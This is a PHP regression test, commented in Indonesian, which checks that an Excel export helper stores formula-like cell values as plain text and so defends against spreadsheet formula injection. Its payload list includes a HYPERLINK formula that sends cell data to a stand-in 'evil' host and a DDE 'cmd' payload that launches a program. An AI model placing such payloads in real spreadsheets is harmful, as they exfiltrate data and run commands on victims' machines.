<?php
// Regresi BE-RPT-05: sel export xlsx tidak boleh menjadi formula walau nilainya diawali "=", "+", "-", "@".
// Run: php tests/excel_export_test.php   (exit 0 = all passed)

if (PHP_SAPI !== 'cli') { http_response_code(404); exit; }

require_once __DIR__ . '/../helpers/excel_export.php'; // memasang SafeExportValueBinder global

use PhpOffice\PhpSpreadsheet\Spreadsheet;

$failures = 0;
$total    = 0;

function check(string $name, bool $actual, bool $expected, int &$failures, int &$total): void {
    $total++;
    if ($actual !== $expected) {
        $failures++;
        echo "FAIL: $name (expected " . var_export($expected, true) . ", got " . var_export($actual, true) . ")" . PHP_EOL;
    } else {
        echo "ok:   $name" . PHP_EOL;
    }
}

$sheet = (new Spreadsheet())->getActiveSheet();
$payloads = [
    'A1' => '=HYPERLINK("http://evil/?d="&A1,"klik")',
    'A2' => '+cmd|" /C calc"!A0',
    'A3' => '-2+3',
    'A4' => '@SUM(1)',
    'A5' => "\tfoo",
    'A6' => "\rbar",
];
foreach ($payloads as $coord => $value) {
    $sheet->setCellValue($coord, $value);
    check("formula-like text stored as string: $coord", $sheet->getCell($coord)->getDataType() === 's', true, $failures, $total);
    // PhpSpreadsheet menormalisasi CR menjadi LF saat menyimpan teks. Itu tidak mengubah tipe sel.
    $expected_value = str_replace("\r", "\n", $value);
    check("value kept (CR normalized): $coord", $sheet->getCell($coord)->getValue() === $expected_value, true, $failures, $total);
}

// Teks biasa dan angka yang sudah diformat tetap teks seperti sebelumnya. Tidak ada perubahan perilaku.
$sheet->setCellValue('B1', 'Budi Santoso');
check('plain text unchanged', $sheet->getCell('B1')->getDataType() === 's', true, $failures, $total);
$sheet->setCellValue('B2', 1234.5);
check('numeric cell still numeric', $sheet->getCell('B2')->getDataType() === 'n', true, $failures, $total);

echo PHP_EOL . ($total - $failures) . "/$total passed" . PHP_EOL;
exit($failures === 0 ? 0 : 1);
